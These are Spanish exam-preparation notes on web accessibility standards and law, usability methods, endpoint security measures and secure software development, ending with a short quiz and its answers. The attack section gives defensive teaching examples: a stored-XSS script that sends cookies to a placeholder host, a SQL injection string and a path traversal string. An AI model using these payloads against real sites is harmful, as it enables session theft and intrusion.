# Tema 8. Accesibilidad, usabilidad y seguridad en el desarrollo y en el puesto de usuario

> **Programa oficial (resumen):** Accesibilidad, diseño universal y usabilidad. Acceso y usabilidad de las tecnologías, productos y servicios relacionados con la sociedad de la información. Confidencialidad y disponibilidad de la información en puestos de usuario final. Conceptos de seguridad en el desarrollo de los sistemas.

## Mapa del tema

```mermaid
mindmap
  root((Tema 8))
    Accesibilidad
      Diseño universal
      WCAG 2.2 y POUR
      Niveles A AA AAA
      UNE-EN 301 549
      RD 1112/2018
      Ley 11/2023
      Observatorio OAW
    Usabilidad
      ISO 9241-11
      Heurísticas de Nielsen
      Diseño centrado en el usuario
      Evaluación
    Puesto de usuario
      Confidencialidad
      Disponibilidad
      Medidas del ENS
    Desarrollo seguro
      S-SDLC
      OWASP Top 10
      Ataques web
      SAST DAST SCA
      CVE CWE CVSS
```

## 1. Accesibilidad y diseño universal

### 1.1 Conceptos

* **Accesibilidad:** condición que deben cumplir los entornos, productos y servicios para que **todas las personas**, incluidas las personas con **discapacidad**, puedan usarlos de forma **autónoma, segura y en igualdad** de condiciones.
* **Accesibilidad web:** que los sitios web y las aplicaciones puedan ser **percibidos, entendidos, navegados y utilizados** por todos, sea cual sea su capacidad o el dispositivo que usen.
* **Diseño universal (o diseño para todos):** diseñar **desde el principio** productos y entornos utilizables por el mayor número posible de personas, **sin necesidad de adaptaciones** posteriores. Lo definió **Ronald Mace** (Universidad de Carolina del Norte, años 90). El concepto aparece en el **Real Decreto Legislativo 1/2013** (Ley General de derechos de las personas con discapacidad, tema 5 del Bloque I).
* **Ajustes razonables:** adaptaciones **concretas** para una persona cuando el diseño universal no basta.

**Los 7 principios del diseño universal:**

| # | Principio | Ejemplo |
|---|---|---|
| 1 | **Uso equitativo** | Una puerta automática sirve a todos |
| 2 | **Flexibilidad de uso** | Elegir entre ratón y teclado |
| 3 | **Uso simple e intuitivo** | Formulario fácil de entender sin formación |
| 4 | **Información perceptible** | Mensajes en texto, sonido e icono |
| 5 | **Tolerancia al error** | Confirmación antes de borrar; deshacer |
| 6 | **Bajo esfuerzo físico** | Botones grandes, sin pulsaciones sostenidas |
| 7 | **Tamaño y espacio para el acceso y el uso** | Zonas táctiles amplias |

**¿Quién se beneficia de la accesibilidad?**

| Tipo de diversidad | Barreras típicas | Productos de apoyo y soluciones |
|---|---|---|
| **Visual** (ceguera, baja visión, daltonismo) | Imágenes sin texto alternativo, poco contraste, información solo por color | **Lectores de pantalla** (**JAWS**, **NVDA**, **VoiceOver**, TalkBack), **magnificadores**, **líneas braille** |
| **Auditiva** | Vídeos sin **subtítulos**, avisos solo sonoros | **Subtítulos**, **transcripciones**, **lengua de signos** |
| **Motora** | Elementos que solo funcionan con ratón, tiempos muy cortos, objetivos pequeños | **Navegación por teclado**, **control por voz**, conmutadores, ratones adaptados |
| **Cognitiva y del aprendizaje** | Textos complejos, navegación confusa | **Lectura fácil**, lenguaje claro, estructura coherente |
| **Situacional / temporal** | Brazo escayolado, sol sobre la pantalla, ruido | Lo mismo: la accesibilidad **beneficia a todos** |

### 1.2 Las pautas WCAG

Las **WCAG** (*Web Content Accessibility Guidelines*, Pautas de Accesibilidad para el Contenido Web) son el **estándar internacional** de accesibilidad web. Las publica la **WAI** (*Web Accessibility Initiative*) del **W3C**.

```mermaid
timeline
    title Versiones de las WCAG
    1999 : WCAG 1.0 (14 pautas, prioridades 1-2-3)
    2008 : WCAG 2.0 (4 principios · ISO/IEC 40500 en 2012)
    2018 : WCAG 2.1 (+17 criterios, móvil, baja visión, cognitivo)
    2023 : WCAG 2.2 (+9 criterios, se elimina 4.1.1 Procesamiento)
    "En desarrollo" : WCAG 3.0
```

**Estructura de WCAG 2.x:**

```mermaid
flowchart TB
    P["<b>4 principios</b> (POUR)"] --> G["<b>13 pautas</b> (objetivos generales)"] --> C["<b>Criterios de conformidad</b><br/>(comprobables, con nivel A, AA o AAA)<br/>WCAG 2.2: 86 criterios"] --> T["<b>Técnicas</b> suficientes y recomendadas<br/>(cómo cumplir cada criterio)"]
```

**Los 4 principios: POUR**

| Principio | Significado | Ejemplos de criterios |
|---|---|---|
| **P**erceptible | La información y la interfaz deben presentarse de forma que los usuarios **puedan percibirlas** | **Texto alternativo** para imágenes (1.1.1); **subtítulos** (1.2.2); no transmitir información **solo con color** (1.4.1); **contraste mínimo 4,5:1** (1.4.3); redimensionar el texto al 200 % (1.4.4) |
| **O**perable | Los componentes y la navegación deben poder **manejarse** | Todo funciona con el **teclado** (2.1.1); **sin trampas de teclado** (2.1.2); **tiempo suficiente** (2.2.1); nada que destelle más de **3 veces por segundo** (2.3.1); **saltar bloques** (2.4.1); **títulos de página** (2.4.2); **foco visible** (2.4.7) |
| **C**omprensible (*Understandable*) | La información y el funcionamiento deben **entenderse** | **Idioma de la página** (`lang`, 3.1.1); comportamiento **predecible** (3.2); **identificar errores** e indicar cómo corregirlos (3.3.1, 3.3.3); **etiquetas** e instrucciones (3.3.2) |
| **R**obusto | El contenido debe poder ser **interpretado de forma fiable** por distintos agentes de usuario, incluidos los **productos de apoyo** | **Nombre, función y valor** de los componentes (4.1.2), con **ARIA** cuando haga falta; mensajes de estado (4.1.3) |

**Niveles de conformidad:**

| Nivel | Significado |
|---|---|
| **A** | Requisitos **mínimos** imprescindibles |
| **AA** | El **nivel exigido** por la normativa europea y española (**incluye los de nivel A**) |
| **AAA** | El nivel más alto. **No se exige** para sitios enteros (algunos contenidos no pueden cumplirlo) |

**Novedades de WCAG 2.2 (2023):** 9 criterios nuevos, entre ellos **foco no oculto** (2.4.11, AA), **movimientos de arrastre** (2.5.7, AA: alternativa a arrastrar), **tamaño mínimo del objetivo táctil** de **24 × 24 píxeles CSS** (2.5.8, AA), **ayuda coherente** (3.2.6, A), **entrada redundante** (3.3.7, A: no pedir dos veces el mismo dato) y **autenticación accesible** (3.3.8, AA: sin pruebas cognitivas como recordar o transcribir, por ejemplo **permitir pegar contraseñas**). Se **eliminó** el criterio **4.1.1 Procesamiento** (*Parsing*), ya obsoleto.

> [!IMPORTANT]
> **Contraste mínimo (1.4.3, nivel AA):** **4,5:1** para el texto normal y **3:1** para el **texto grande** (≥ 18 puntos, o ≥ 14 puntos en negrita). Para el nivel AAA (1.4.6): 7:1 y 4,5:1. Los componentes de interfaz y los gráficos necesitan **3:1** (1.4.11).

**WAI-ARIA** (*Accessible Rich Internet Applications*): atributos que añaden **semántica** para los productos de apoyo cuando el HTML nativo no basta (componentes dinámicos): `role="dialog"`, `aria-label`, `aria-expanded`, `aria-live`, `aria-describedby`.

> [!TIP]
> **Primera regla de ARIA:** si existe un **elemento HTML nativo** con la semántica y el comportamiento que necesitas (`<button>`, `<nav>`, `<input type="checkbox">`), **úsalo en lugar de ARIA**. «Ningún ARIA es mejor que un mal ARIA».

### 1.3 Normas técnicas

| Norma | Contenido |
|---|---|
| **UNE-EN 301 549** (V3.2.1, 2022) | **Norma europea armonizada** de requisitos de accesibilidad de **productos y servicios TIC** (web, documentos, software, móviles, hardware). Para la web **incorpora los criterios de WCAG 2.1 nivel AA**. **Cumplirla da presunción de conformidad** con el RD 1112/2018. |
| **ISO/IEC 40500** | WCAG 2.0 como norma ISO (2012). En 2025 se publicó la versión que adopta **WCAG 2.2**. |
| **UNE 139803:2012** | Antigua norma española de accesibilidad web (basada en WCAG 2.0), **sustituida** por la UNE-EN 301 549 |
| **UNE 153101 EX** | **Lectura fácil** |
| **PDF/UA** (ISO 14289) | PDF accesibles |

> [!NOTE]
> La UNE-EN 301 549 vigente se basa en **WCAG 2.1**. Hay una revisión en marcha para incorporar WCAG 2.2. Mientras tanto, aplicar **WCAG 2.2 AA** es la **buena práctica** recomendada (cumple de sobra con 2.1).

### 1.4 Normativa: el Real Decreto 1112/2018

El **Real Decreto 1112/2018, de 7 de septiembre**, sobre **accesibilidad de los sitios web y aplicaciones para dispositivos móviles del sector público**, transpone la **Directiva (UE) 2016/2102**.

| Aspecto | Regulación |
|---|---|
| **Ámbito subjetivo** | **Todo el sector público** (AGE, CCAA, entidades locales, universidades públicas…). También algunas entidades privadas: las que reciben **financiación pública** para sus webs y las que prestan servicios públicos (educación, sanidad, servicios sociales, transporte…) |
| **Ámbito objetivo** | **Sitios web**, **aplicaciones móviles** e **intranets/extranets** |
| **Requisito** | Ser **perceptibles, operables, comprensibles y robustos**. **Presunción de conformidad** si se cumple la **UNE-EN 301 549** |
| **Plazos de aplicación** | Sitios web **nuevos**: 20 de septiembre de **2019**. Sitios web **existentes**: 20 de septiembre de **2020**. **Aplicaciones móviles**: 23 de junio de **2021** |
| **Excepciones** | Ficheros ofimáticos publicados antes del 20/09/2018 (salvo que se necesiten para un trámite activo), **multimedia en directo**, **mapas** en línea (si se ofrece la información esencial de otra forma), contenidos de **terceros** no financiados ni controlados, **archivos** que ya no se actualizan, reproducciones de piezas de **patrimonio** que no puedan hacerse accesibles. También se puede alegar **carga desproporcionada** |
| **Declaración de accesibilidad** | **Obligatoria** en cada sitio y aplicación, en un **modelo común**, accesible desde **todas las páginas** (normalmente en el pie). Indica el **nivel de cumplimiento** (total, parcial o no conforme), el contenido **no accesible** y por qué, el **mecanismo de comunicación** y el **procedimiento de aplicación**. **Se revisa y actualiza al menos una vez al año.** |
| **Comunicaciones y quejas** | El usuario puede **comunicar** problemas, **solicitar información** en formato accesible y presentar **quejas**. Plazo de respuesta: **20 días hábiles**. Si no le satisface, puede presentar una **reclamación** (procedimiento de aplicación) |
| **Unidades responsables de accesibilidad** | Cada ministerio y organismo designa una unidad que vela por el cumplimiento, atiende las quejas y elabora informes |
| **Seguimiento** | Revisiones periódicas con la metodología de la **Comisión Europea** (**revisión simplificada** de muchos sitios y **en profundidad** de una muestra). El **Observatorio de Accesibilidad Web (OAW)** de la **SGAD** realiza las revisiones y publica los informes |
| **Informes** | España informa a la **Comisión Europea** cada **3 años** |

> [!TIP]
> **Herramientas de evaluación:** automáticas (**WAVE**, **axe**, Lighthouse, el **analizador del OAW**) y **revisión manual**, que es imprescindible: **ninguna herramienta automática detecta más que una parte de los problemas** (por ejemplo, no sabe si un texto alternativo describe bien una imagen). Hay que probar **con teclado** y **con lector de pantalla**.

### 1.5 Otras normas

| Norma | Contenido |
|---|---|
| **Directiva (UE) 2019/882** (**Acta Europea de Accesibilidad**) y **Ley 11/2023** que la transpone | Requisitos de accesibilidad de **productos y servicios** también del **sector privado**: comercio electrónico, banca, libros electrónicos, transporte, **ordenadores y teléfonos**, cajeros, terminales de pago… **Aplicable desde el 28 de junio de 2025** |
| **RDLeg 1/2013** | Ley General de derechos de las personas con discapacidad (igualdad, **diseño universal**, accesibilidad) |
| **Ley 39/2015 y RD 203/2021** | Los canales electrónicos de la Administración deben ser accesibles |
| **Ley 27/2007** | Reconoce las **lenguas de signos** españolas |

## 2. Usabilidad

### 2.1 Definición

**Usabilidad (ISO 9241-11):** grado en que un producto puede ser usado por **usuarios específicos** para conseguir **objetivos específicos** con:

| Atributo | Qué mide | Ejemplo de métrica |
|---|---|---|
| **Eficacia** | **Precisión y completitud** con que se logran los objetivos | % de usuarios que consiguen pedir la cita |
| **Eficiencia** | **Recursos** empleados (tiempo, esfuerzo) | Tiempo medio para pedir la cita |
| **Satisfacción** | **Comodidad** y actitud positiva del usuario | Cuestionario **SUS** (*System Usability Scale*) |

…en un **contexto de uso** determinado.

**Atributos de Jakob Nielsen:** **facilidad de aprendizaje**, **eficiencia** de uso, **facilidad de recordar** (*memorability*), **pocos errores** (y fáciles de recuperar) y **satisfacción**.

| Accesibilidad | Usabilidad | Experiencia de usuario (UX) |
|---|---|---|
| Que **todos puedan** usarlo | Que se use con **eficacia, eficiencia y satisfacción** | **Todo** lo que siente el usuario antes, durante y después del uso (ISO 9241-210) |

### 2.2 Las 10 heurísticas de Nielsen

| # | Heurística | Ejemplo en una sede electrónica |
|---|---|---|
| 1 | **Visibilidad del estado del sistema** | Barra de progreso «Paso 2 de 4»; aviso de «Guardando…» |
| 2 | **Relación entre el sistema y el mundo real** | Hablar el **lenguaje del ciudadano** («pedir cita»), no el interno («alta en SIGECI») |
| 3 | **Control y libertad del usuario** | Botones «Atrás», «Cancelar», **deshacer** |
| 4 | **Consistencia y estándares** | El mismo botón con el mismo nombre y lugar en todas las páginas |
| 5 | **Prevención de errores** | Calendario que no deja elegir días festivos |
| 6 | **Reconocer mejor que recordar** | Mostrar las opciones en vez de obligar a recordar códigos |
| 7 | **Flexibilidad y eficiencia de uso** | Atajos para usuarios expertos |
| 8 | **Diseño estético y minimalista** | Solo la información relevante |
| 9 | **Ayudar a reconocer, diagnosticar y recuperarse de los errores** | «El NIF debe tener 8 números y una letra», no «Error 0x45» |
| 10 | **Ayuda y documentación** | Preguntas frecuentes, ayuda contextual |

### 2.3 Diseño centrado en el usuario y evaluación

**Diseño centrado en el usuario (DCU, ISO 9241-210):** proceso **iterativo** que implica a los usuarios en todas las fases:

```mermaid
flowchart LR
    A["1. Entender el<br/>contexto de uso"] --> B["2. Especificar los<br/>requisitos del usuario"] --> C["3. Producir<br/>soluciones de diseño<br/>(prototipos)"] --> D["4. Evaluar con<br/>usuarios"]
    D -- "iterar" --> A
```

| Método | Tipo | Descripción |
|---|---|---|
| **Evaluación heurística** | **Por expertos** (sin usuarios) | 3-5 expertos revisan la interfaz contra las heurísticas |
| **Recorrido cognitivo** | Por expertos | Simular paso a paso la tarea de un usuario nuevo |
| **Test con usuarios** | **Con usuarios** | Usuarios reales hacen tareas mientras se les observa (**pensar en voz alta**). Según Nielsen, **5 usuarios** descubren la **mayoría (~85 %)** de los problemas |
| **Ordenación de tarjetas** (*card sorting*) | Con usuarios | Los usuarios agrupan contenidos: sirve para diseñar la **arquitectura de la información** y los menús |
| **Seguimiento ocular** (*eye tracking*) | Con usuarios | Dónde mira el usuario (mapas de calor; patrón en **F**) |
| **Test A/B** | Con usuarios reales | Comparar dos versiones con tráfico real |
| **Encuestas** (SUS) y **analítica web** | Con usuarios | Métricas de satisfacción y de comportamiento |
| **Personas** y **escenarios** | Diseño | Arquetipos de usuarios para guiar el diseño |
| **Prototipos** | Diseño | De **baja fidelidad** (bocetos en papel, *wireframes*) a **alta fidelidad** (interactivos) |

## 3. Confidencialidad y disponibilidad en el puesto de usuario

El **puesto de usuario** (ordenador, portátil, móvil) es la **puerta de entrada** de la mayoría de los ataques (correo de *phishing*, USB, navegación). El **ENS** (RD 311/2022, tema 8 del Bloque I) incluye medidas específicas de **protección de los equipos** (**mp.eq**).

### 3.1 Confidencialidad (que solo acceda quien debe)

| Medida | Descripción | Medida del ENS |
|---|---|---|
| **Puesto de trabajo despejado** | Mesa sin papeles ni soportes con información; guardar bajo llave | **mp.eq.1** |
| **Bloqueo del puesto** | **Bloquear la sesión** al ausentarse (**Win + L**) y bloqueo **automático** por inactividad | **mp.eq.2** |
| **Protección de portátiles y móviles** | Inventario, **cifrado**, no dejarlos sin vigilancia, borrado remoto | **mp.eq.3** |
| **Cifrado de disco** | **BitLocker** (Windows), **LUKS** (Linux), FileVault (macOS): si roban el equipo, los datos no se pueden leer | mp.eq.3 / mp.si.2 |
| **Autenticación robusta** | Contraseñas largas, **doble factor (MFA)**, tarjeta criptográfica o certificado | op.acc |
| **Mínimo privilegio** | El usuario **no es administrador** de su equipo | op.acc.4 |
| **Control de soportes extraíbles** | Bloquear o cifrar los USB; etiquetado y custodia | mp.si |
| **Borrado seguro y destrucción** | Antes de reutilizar o desechar un soporte: **borrado seguro** (sobrescritura) o **destrucción física** | **mp.si.5** |
| **Filtro de privacidad** y cuidado con las miradas ajenas (*shoulder surfing*) | Especialmente en lugares públicos | |
| **Concienciación** | Formación contra el **phishing** y la **ingeniería social** | mp.per.3 |
| **Teletrabajo seguro** | **VPN** corporativa, equipos gestionados, no usar redes wifi públicas sin protección | |

### 3.2 Disponibilidad (que la información esté cuando se necesite)

| Medida | Descripción |
|---|---|
| **Copias de seguridad** | Guardar la información en **unidades de red** o en la nube corporativa (con copia), **no solo en el disco local**. Regla **3-2-1** (Bloque IV) |
| **Protección frente a malware** | **Antivirus / EDR** actualizado; el **ransomware** amenaza sobre todo la disponibilidad |
| **Actualizaciones** | Parches del sistema operativo y de las aplicaciones (**gestión de parches**) |
| **Configuración de seguridad** (*bastionado*) | Según las guías **CCN-STIC** (por ejemplo, la serie 500 para Windows o la 600 para otros sistemas); desactivar lo innecesario |
| **Alimentación** | **SAI** en los puestos críticos |
| **Imágenes y despliegue** | Poder **reinstalar** rápidamente un puesto a partir de una imagen corporativa |
| **Soporte y gestión de incidencias** | Centro de atención a usuarios (CAU), ITIL |
| **Gestión centralizada** | Directivas de grupo (**GPO**), gestión de dispositivos móviles (**MDM**) |

> [!CAUTION]
> **Las 3 reglas de oro para el usuario:** **bloquea** la pantalla al levantarte, **no abras** adjuntos ni enlaces inesperados (comprueba siempre el remitente) y **no conectes** dispositivos USB de origen desconocido. Ante cualquier sospecha, **avisa** al CAU o al equipo de seguridad.

## 4. Seguridad en el desarrollo de sistemas

### 4.1 Principios

| Principio | Significado |
|---|---|
| **Seguridad desde el diseño** (*security by design*) | La seguridad se tiene en cuenta **desde los requisitos**, no se añade al final |
| **Seguridad por defecto** (*by default*) | La configuración por defecto debe ser **la más segura** (todo cerrado salvo lo necesario). Es también un principio del **RGPD** (art. 25, privacidad desde el diseño y por defecto) y del ENS |
| **Mínimo privilegio** | Cada componente y usuario tiene **solo los permisos que necesita** |
| **Defensa en profundidad** | **Varias capas** de protección: si una falla, otra frena el ataque |
| **Fallar de forma segura** | Ante un error, denegar el acceso y no mostrar detalles internos |
| **No confiar en la entrada** | **Validar** todas las entradas (en el **servidor**) y **codificar** las salidas |
| **Mínima superficie de ataque** | Eliminar funciones, puertos y servicios innecesarios |
| **Separación de funciones**, **no seguridad por oscuridad** | La seguridad no debe depender de que el atacante no conozca el diseño |

### 4.2 Ciclo de vida de desarrollo seguro (S-SDLC)

```mermaid
flowchart LR
    R["<b>Requisitos</b><br/>requisitos de seguridad,<br/>casos de abuso,<br/>categoría ENS"] --> D["<b>Diseño</b><br/>modelado de amenazas<br/>(STRIDE)"] --> I["<b>Implementación</b><br/>codificación segura,<br/>revisión de código,<br/><b>SAST</b>, <b>SCA</b>"] --> P["<b>Pruebas</b><br/><b>DAST</b>, IAST,<br/>pruebas de penetración"] --> DE["<b>Despliegue</b><br/>bastionado,<br/>gestión de secretos"] --> O["<b>Operación</b><br/>monitorización,<br/>parches, respuesta<br/>a incidentes"]
    O -. "mejora continua" .-> R
```

**Modelos de referencia:** **Microsoft SDL**, **OWASP SAMM** (modelo de madurez), **NIST SSDF**, y en España las medidas del ENS **mp.sw.1** (desarrollo de aplicaciones: entorno de desarrollo separado del de producción, sin datos reales en pruebas, seguridad en el ciclo de vida) y **mp.sw.2** (**aceptación y puesta en servicio**: pruebas antes de pasar a producción).

**Modelado de amenazas con STRIDE** (Microsoft):

| Amenaza | Propiedad que ataca | Ejemplo |
|---|---|---|
| **S**poofing (suplantación) | **Autenticación** | Robar las credenciales de otro |
| **T**ampering (manipulación) | **Integridad** | Modificar el importe de una petición |
| **R**epudiation (repudio) | **No repudio** | «Yo no envié esa solicitud» (faltan registros) |
| **I**nformation disclosure (revelación) | **Confidencialidad** | Mensajes de error con trazas internas |
| **D**enial of service (denegación de servicio) | **Disponibilidad** | Saturar el servidor |
| **E**levation of privilege (elevación de privilegios) | **Autorización** | Un usuario normal accede a funciones de administrador |

### 4.3 OWASP Top 10

**OWASP** (*Open Worldwide Application Security Project*) es una comunidad abierta que publica guías y herramientas de seguridad de aplicaciones. Su documento más conocido es el **OWASP Top 10**, los **10 riesgos más críticos** de las aplicaciones web.

| # | **OWASP Top 10:2021** | Ejemplo y defensa |
|---|---|---|
| **A01** | **Pérdida de control de acceso** (*Broken Access Control*) | Cambiar `/expedientes/123` por `/124` y ver uno ajeno (**IDOR**). **Defensa:** comprobar la autorización **en el servidor** en cada petición; denegar por defecto |
| **A02** | **Fallos criptográficos** | Datos sensibles sin cifrar, HTTP sin TLS, contraseñas en MD5. **Defensa:** TLS, cifrado fuerte, **hash de contraseñas** con bcrypt, scrypt o **Argon2** con sal |
| **A03** | **Inyección** (SQL, comandos del sistema operativo, LDAP…) **e XSS** | **Defensa:** **consultas parametrizadas**, validación y **codificación de la salida** |
| **A04** | **Diseño inseguro** | Fallos de la lógica de negocio. **Defensa:** modelado de amenazas, patrones seguros |
| **A05** | **Configuración de seguridad incorrecta** | Contraseñas por defecto, listado de directorios, errores detallados, servicios innecesarios. **Defensa:** bastionado automatizado (guías CCN-STIC) |
| **A06** | **Componentes vulnerables y desactualizados** | Una biblioteca con una vulnerabilidad conocida (como **Log4Shell**, 2021). **Defensa:** inventario (**SBOM**), **SCA**, actualizar |
| **A07** | **Fallos de identificación y autenticación** | Fuerza bruta, sesiones que no caducan, contraseñas débiles. **Defensa:** **MFA**, bloqueo tras intentos fallidos, gestión segura de sesiones |
| **A08** | **Fallos de integridad del software y de los datos** | Actualizaciones sin firmar, deserialización insegura, *pipelines* CI/CD comprometidos. **Defensa:** **firma** del código, verificar la integridad |
| **A09** | **Fallos en el registro y la monitorización** de seguridad | No detectar un ataque por falta de *logs*. **Defensa:** registrar los eventos de seguridad, alertas, SIEM |
| **A10** | **Falsificación de peticiones del lado del servidor (SSRF)** | Engañar al servidor para que haga peticiones a sistemas internos. **Defensa:** listas blancas de destinos |

> [!NOTE]
> OWASP publicó a finales de **2025** una nueva edición (**OWASP Top 10:2025**). El control de acceso sigue en primer lugar; la **configuración incorrecta** sube al segundo puesto; aparecen los **fallos en la cadena de suministro del software** (ampliando los «componentes vulnerables») y el **manejo incorrecto de condiciones excepcionales**; y SSRF se integra en el control de acceso. Como el temario y muchos test todavía se basan en la edición **2021**, apréndete la tabla anterior y ten en cuenta estos cambios.

**Otros proyectos de OWASP:** **ASVS** (*Application Security Verification Standard*, requisitos verificables de seguridad), **Testing Guide** (guía de pruebas), **Cheat Sheets**, **ZAP** (escáner DAST libre, hoy mantenido fuera de OWASP como **ZAP by Checkmarx**), **Dependency-Check** (SCA), **OWASP Mobile Top 10** y **API Security Top 10**.

### 4.4 Ataques web más importantes

| Ataque | Cómo funciona | Defensa principal |
|---|---|---|
| **Inyección SQL** | Introducir código SQL en una entrada que se concatena en una consulta (`' OR '1'='1`) | **Consultas parametrizadas**, ORM, mínimo privilegio en la BD |
| **XSS** (*Cross-Site Scripting*) | Inyectar **JavaScript** que se ejecuta en el navegador de **otros usuarios** (robo de sesión, suplantación). Tipos: **reflejado** (en la URL), **almacenado** (guardado en la BD, el más peligroso) y **basado en DOM** | **Codificar la salida** según el contexto (HTML, atributo, JavaScript), **CSP**, cookies **HttpOnly**, validar la entrada |
| **CSRF** (*Cross-Site Request Forgery*) | Una web maliciosa hace que el navegador de la víctima, **con su sesión abierta**, envíe una petición no deseada (transferencia, cambio de correo) | **Token anti-CSRF** único por formulario, cookies **SameSite**, pedir confirmación o reautenticación |
| **Secuestro de sesión** | Robar o fijar el identificador de sesión | **HTTPS**, `Secure` + `HttpOnly`, regenerar el ID al iniciar sesión, caducidad |
| **Fuerza bruta / relleno de credenciales** (*credential stuffing*) | Probar muchas contraseñas o credenciales filtradas | **MFA**, bloqueo o retardo, CAPTCHA, detección |
| **Recorrido de directorios** (*path traversal*) | `../../etc/passwd` para leer ficheros fuera de la carpeta | Validar y normalizar rutas; listas blancas |
| **Clickjacking** | Superponer una página invisible para que el usuario haga clic sin saberlo | Cabeceras **`X-Frame-Options`** o `frame-ancestors` de CSP |
| **Deserialización insegura** | Objetos serializados manipulados que ejecutan código al deserializarse | No deserializar datos no fiables; firmar |
| **Inyección de comandos** | La entrada llega a una orden del sistema operativo | No usar el *shell*; API seguras; validar |

**Ejemplo de XSS almacenado y su defensa:**

```html
<!-- Un atacante escribe como "comentario": -->
<script>fetch('https://malo.example/robar?c=' + document.cookie)</script>

<!-- ❌ Si la aplicación lo inserta tal cual en la página, se ejecuta en el navegador de cada visitante.
     ✅ Si lo codifica, se muestra como texto inofensivo: -->
&lt;script&gt;fetch(...)&lt;/script&gt;
```

### 4.5 Pruebas de seguridad del software

| Técnica | Qué hace | Cuándo | Necesita ejecutar la aplicación |
|---|---|---|---|
| **SAST** (*Static Application Security Testing*) | Analiza el **código fuente** sin ejecutarlo (caja blanca) | Desarrollo, en cada *commit* | **No** |
| **DAST** (*Dynamic*) | Ataca la aplicación **en ejecución** desde fuera (caja negra) | Pruebas | **Sí** |
| **IAST** (*Interactive*) | Agentes **dentro** de la aplicación en ejecución observan el flujo mientras se prueba | Pruebas | Sí |
| **SCA** (*Software Composition Analysis*) | Busca **vulnerabilidades conocidas** en las **dependencias** de terceros; genera el **SBOM** | Continuo | No |
| **RASP** (*Runtime Application Self-Protection*) | Protección **dentro** de la aplicación en producción | Producción | Sí |
| **Pruebas de penetración** (*pentesting*) | Expertos simulan un ataque real | Antes de producción y periódicamente | Sí |
| **Revisión manual de código** | Revisión entre pares centrada en la seguridad | Desarrollo | No |
| **Fuzzing** | Enviar entradas aleatorias o malformadas para provocar fallos | Pruebas | Sí |

> [!TIP]
> En España, el **CCN-CERT** ofrece herramientas y guías para el desarrollo seguro (serie **CCN-STIC**), y el ENS exige que las aplicaciones se prueben antes de su puesta en producción (**mp.sw.2**). Recuerda: **SAST = código (estático)**; **DAST = aplicación en marcha (dinámico)**.

### 4.6 Catálogos de vulnerabilidades

| Sigla | Qué es | Ejemplo |
|---|---|---|
| **CVE** (*Common Vulnerabilities and Exposures*) | **Identificador** único de una **vulnerabilidad concreta** en un producto concreto. Lo gestiona **MITRE**. | **CVE-2021-44228** (Log4Shell, en Apache Log4j) |
| **CWE** (*Common Weakness Enumeration*) | Catálogo de **tipos de debilidades** (categorías) | **CWE-79** (XSS), **CWE-89** (inyección SQL) |
| **CVSS** (*Common Vulnerability Scoring System*) | **Puntuación de gravedad** de **0 a 10** (versiones 3.1 y **4.0**) | Log4Shell: **10.0 (crítica)** |
| **NVD** (*National Vulnerability Database*, NIST) | Base de datos de CVE enriquecidos con CVSS | |
| **KEV** (CISA) | Catálogo de vulnerabilidades **explotadas activamente** | |

**Rangos CVSS v3:** Ninguna 0.0 · **Baja 0.1-3.9** · **Media 4.0-6.9** · **Alta 7.0-8.9** · **Crítica 9.0-10.0**.

## 5. Resumen para repasar

* **Diseño universal** (Ronald Mace): 7 principios; diseñar para todos **desde el principio**. **Ajustes razonables** para casos concretos.
* **WCAG** (WAI del W3C): **2.0** (2008, ISO/IEC 40500), **2.1** (2018), **2.2** (2023: 86 criterios, **objetivo de 24 × 24 px**, autenticación accesible, se elimina 4.1.1).
* **POUR: perceptible, operable, comprensible, robusto.** Niveles **A < AA (el exigido) < AAA**. **Contraste 4,5:1** (texto grande 3:1).
* **UNE-EN 301 549** (basada en **WCAG 2.1 AA**) → **presunción de conformidad**.
* **RD 1112/2018** (Directiva 2016/2102): **web y apps móviles del sector público**; plazos 2019 (nuevos), 2020 (existentes), **2021 (apps)**; **declaración de accesibilidad** (revisión anual); quejas con respuesta en **20 días hábiles**; **OAW**; informe a la CE cada 3 años.
* **Ley 11/2023** (Acta Europea de Accesibilidad): productos y servicios privados, desde el **28/06/2025**.
* **Usabilidad (ISO 9241-11): eficacia, eficiencia y satisfacción** en un contexto de uso. **10 heurísticas de Nielsen**. **DCU (ISO 9241-210)**. **5 usuarios ≈ 85 % de los problemas**.
* **Puesto:** **mp.eq.1** despejado, **mp.eq.2** bloqueo, **mp.eq.3** portátiles; cifrado, MFA, mínimo privilegio, USB, borrado seguro (**mp.si.5**); copias, antimalware, parches, bastionado CCN-STIC.
* **Desarrollo seguro:** por diseño y por defecto, mínimo privilegio, defensa en profundidad; **S-SDLC**; **STRIDE**; ENS **mp.sw.1/mp.sw.2**.
* **OWASP Top 10:2021:** **A01 control de acceso**, A02 criptografía, **A03 inyección (incluye XSS)**, A04 diseño inseguro, A05 configuración, A06 componentes vulnerables, A07 autenticación, A08 integridad, A09 registro, A10 SSRF.
* **XSS** → codificar salida + CSP; **CSRF** → token + SameSite; **SQLi** → parametrizar.
* **SAST** (código) / **DAST** (en ejecución) / IAST / **SCA** (dependencias). **CVE** (vulnerabilidad concreta), **CWE** (tipo de debilidad), **CVSS** (gravedad 0-10).

## 🧪 Test de autoevaluación

**1.** ¿Cuáles son los cuatro principios en los que se organizan las pautas WCAG 2.x?
- a) Perceptible, operable, comprensible y robusto
- b) Accesible, usable, seguro y eficiente
- c) Confidencialidad, integridad, disponibilidad y trazabilidad
- d) Visible, audible, táctil y cognitivo

<details><summary>Solución</summary>

**Correcta: a)** Son los principios POUR: perceptible, operable, comprensible (understandable) y robusto.

</details>

**2.** ¿Qué nivel de conformidad de las WCAG exige la normativa española para los sitios web del sector público?
- a) A
- b) AA
- c) AAA
- d) No exige ningún nivel

<details><summary>Solución</summary>

**Correcta: b)** La UNE-EN 301 549, a la que remite el RD 1112/2018, recoge los criterios de nivel A y AA.

</details>

**3.** Según WCAG (criterio 1.4.3, nivel AA), ¿cuál es la relación de contraste mínima para el texto de tamaño normal?
- a) 3:1
- b) 4,5:1
- c) 7:1
- d) 10:1

<details><summary>Solución</summary>

**Correcta: b)** 4,5:1 para el texto normal y 3:1 para el texto grande. 7:1 corresponde al nivel AAA.

</details>

**4.** ¿Qué norma regula la accesibilidad de los sitios web y aplicaciones móviles del sector público en España?
- a) Real Decreto 1112/2018
- b) Real Decreto 311/2022
- c) Real Decreto 4/2010
- d) Ley 34/2002

<details><summary>Solución</summary>

**Correcta: a)** El RD 1112/2018, que transpone la Directiva (UE) 2016/2102. El RD 311/2022 es el ENS, el RD 4/2010 el ENI y la Ley 34/2002 la LSSI.

</details>

